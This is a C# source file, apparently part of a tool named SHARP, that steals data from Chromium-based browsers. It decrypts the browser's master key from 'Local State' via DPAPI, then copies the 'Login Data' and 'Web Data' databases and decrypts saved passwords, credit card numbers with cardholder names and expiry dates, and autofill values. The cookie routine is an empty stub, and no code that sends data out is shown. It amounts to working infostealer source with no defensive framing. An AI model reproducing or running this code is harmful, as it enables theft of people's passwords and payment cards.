using System;
using System.Collections.Generic;
using System.IO;
using System.Linq;
using System.Security.Cryptography;
using System.Text;
using System.Threading.Tasks;

namespace SHARP
{
    class BRWSR
    {
        internal static string GenerateRandomString(int length)
        {
            Random random = new Random();
            string chars = "0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz";
            StringBuilder result = new StringBuilder();

            for (int i = 0; i < length; i++)
                result.Append(chars[random.Next(0, chars.Length)]);

            return result.ToString();
        }

        private static string ExtractEncryptedKey(string text)
        {
            const string keyStart = "\"encrypted_key\":\"";
            const string keyEnd = "\"";
            int startIndex = text.IndexOf(keyStart, StringComparison.Ordinal);
            if (startIndex == -1)
            {
                return null;
            }
            startIndex += keyStart.Length;
            int endIndex = text.IndexOf(keyEnd, startIndex, StringComparison.Ordinal);
            if (endIndex == -1)
            {
                return null;
            }
            return text.Substring(startIndex, endIndex - startIndex);
        }

        public static async Task<byte[]> GetEncryptionKey(string BrowserPath)
        {
            byte[] key = null;

            string localStatePath = Path.Combine(BrowserPath, "Local State");
            if (File.Exists(localStatePath))
            {
                try
                {
                    string content;

                    using (FileStream fs = new FileStream(localStatePath, FileMode.Open, FileAccess.Read,
                               FileShare.ReadWrite))
                    {
                        using (StreamReader reader = new StreamReader(fs))
                        {
                            content = await reader.ReadToEndAsync();
                        }
                    }

                    string encryptedKey = ExtractEncryptedKey(content);
                    key = ProtectedData.Unprotect(Convert.FromBase64String(encryptedKey).Skip(5).ToArray(), null,
                        DataProtectionScope.CurrentUser);
                }
                catch (Exception e)
                {
                    Console.WriteLine(e.ToString());
                }
            }
            

            if (!(key is null))
            {

                return key;
            }

            return null;
        }

        static private byte[] DecryptData(byte[] buffer, byte[] key)
        {
            byte[] decryptedData = null;


            if (key == null)
            {
                return null;
            }
            
            try
            {

                string bufferString = Encoding.Default.GetString(buffer);
                if (bufferString.StartsWith("v10") || bufferString.StartsWith("v11"))
                {
                    byte[] iv = buffer.Skip(3).Take(12).ToArray();
                    byte[] cipherText = buffer.Skip(15).ToArray();

                    byte[] tag = cipherText.Skip(cipherText.Length - 16).ToArray();
                    cipherText = cipherText.Take(cipherText.Length - tag.Length).ToArray();

                    decryptedData = new AesGcm().Decrypt(key, iv, null, cipherText, tag);
                }
                else
                {
                    decryptedData = ProtectedData.Unprotect(buffer, null, DataProtectionScope.CurrentUser);
                }
            }
            catch (Exception e)
            {
                Console.WriteLine($"Failed to decrypt {e}");
            }

            return decryptedData;
        }


        public static async Task<PasswordFormat[]> GetPasswords(string BrowserPath, byte[] key)
        {
            var passwords = new List<PasswordFormat>();

           
            string[] loginDataPaths = await Task.Run(() =>
            Directory.GetFiles(BrowserPath, "Login Data", SearchOption.AllDirectories));

            foreach (string loginDataPath in loginDataPaths)
            {
                try
                {
                retry:
                    string tempLoginDataPath = Path.Combine(Path.GetTempPath(), GenerateRandomString(30));
                    if (File.Exists(tempLoginDataPath)) goto retry;

                    File.Copy(loginDataPath, tempLoginDataPath);

                    SQLiteHandler handler = new SQLiteHandler(tempLoginDataPath);

                    if (!handler.ReadTable("logins"))
                        continue;

                    for (int i = 0; i < handler.GetRowCount(); i++)
                    {
                        string url = handler.GetValue(i, "origin_url");
                        string username = handler.GetValue(i, "username_value");
                        byte[] encryptedPassword = Encoding.Default.GetBytes(handler.GetValue(i, "password_value"));

                        byte[] password = DecryptData(encryptedPassword, key);

                        if (!string.IsNullOrWhiteSpace(url) && !string.IsNullOrWhiteSpace(username) &&
                                !(password is null) && password.Length > 0)
                        {
                            passwords.Add(new PasswordFormat(username, Encoding.UTF8.GetString(password), url));
                        }
                    }

                    File.Delete(tempLoginDataPath);
                }
                catch (Exception e)
                {
                    Console.WriteLine(e);
                }
            }
            

            return passwords.ToArray();
        }


        public static async Task<CookieFormat[]> GetCookies(string BrowserPath)
        {
            var cookies = new List<CookieFormat>();

            
            
            

            return cookies.ToArray();
        }



        static string GetUTF8(string sNonUtf8)
        {
            try
            {
                byte[] bData = Encoding.Default.GetBytes(sNonUtf8);
                return Encoding.UTF8.GetString(bData);
            }
            catch { return sNonUtf8; }
        }


        public static async Task<AutoFilesFormat[]> GetAutoFiles(string BrowserPath)
        {
            var autofiles = new List<AutoFilesFormat>();


                string[] autofilePath = await Task.Run(() =>
                    Directory.GetFiles(BrowserPath, "Web Data", SearchOption.AllDirectories));

                foreach (string autofileFile in autofilePath)
                {
                    try
                    {
                    retry:
                        string tempautofilesFilePath = Path.Combine(Path.GetTempPath(), GenerateRandomString(20));
                        if (File.Exists(tempautofilesFilePath)) goto retry;
                        File.Copy(autofileFile, tempautofilesFilePath);

                        SQLiteHandler handler = new SQLiteHandler(tempautofilesFilePath);
                        if (!handler.ReadTable("autofill"))
                            continue;

                        for (int i = 0; i < handler.GetRowCount(); i++)
                        {
                            string name = GetUTF8(handler.GetValue(i, "name"));
                            string value = GetUTF8(handler.GetValue(i, "value"));
                            if (name != null && value != null)
                                autofiles.Add(new AutoFilesFormat(name, value));

                        }
                        File.Delete(tempautofilesFilePath);
                    }
                    catch (Exception ex)
                    {
                        Console.WriteLine(ex);
                    }

                }
            return autofiles.ToArray();
        }



        internal static async Task<CreditCardFormat[]> GetCreditCards(string BrowserPath, byte[] key)
        {
            var creditcards = new List<CreditCardFormat>();

                string[] creditcardsPaths = await Task.Run(() =>
                    Directory.GetFiles(BrowserPath, "Web Data", SearchOption.AllDirectories));

                foreach (string creditcardsPath in creditcardsPaths)
                {
                    try
                    {
                        string tempcreditcardsFilePath = Path.Combine(Path.GetTempPath(), GenerateRandomString(37));
                        File.Copy(creditcardsPath, tempcreditcardsFilePath);

                        SQLiteHandler handler = new SQLiteHandler(tempcreditcardsFilePath);
                        if (!handler.ReadTable("credit_cards"))
                            continue;


                         for (int i = 0; i < handler.GetRowCount(); i++)
                         {
                            byte[] encryptedNumber = Encoding.Default.GetBytes(handler.GetValue(i, "card_number_encrypted"));
                            Console.WriteLine(handler.GetValue(i, "card_number_encrypted"));
                            string Name = GetUTF8(handler.GetValue(i, "name_on_card"));
                            string ExpMonth = GetUTF8(handler.GetValue(i, "expiration_month"));
                            string ExpYear = GetUTF8(handler.GetValue(i, "expiration_year"));

                            byte[] Number = DecryptData(encryptedNumber,  key);

                            if (Number != null)creditcards.Add(new CreditCardFormat(Encoding.UTF8.GetString(Number), ExpYear, ExpMonth, Name));          
                         }
                         File.Delete(tempcreditcardsFilePath);  
                    }
                    catch (Exception ex)
                    {
                        Console.WriteLine(ex);
                    }
                }

            return creditcards.ToArray();
        }
    }
}
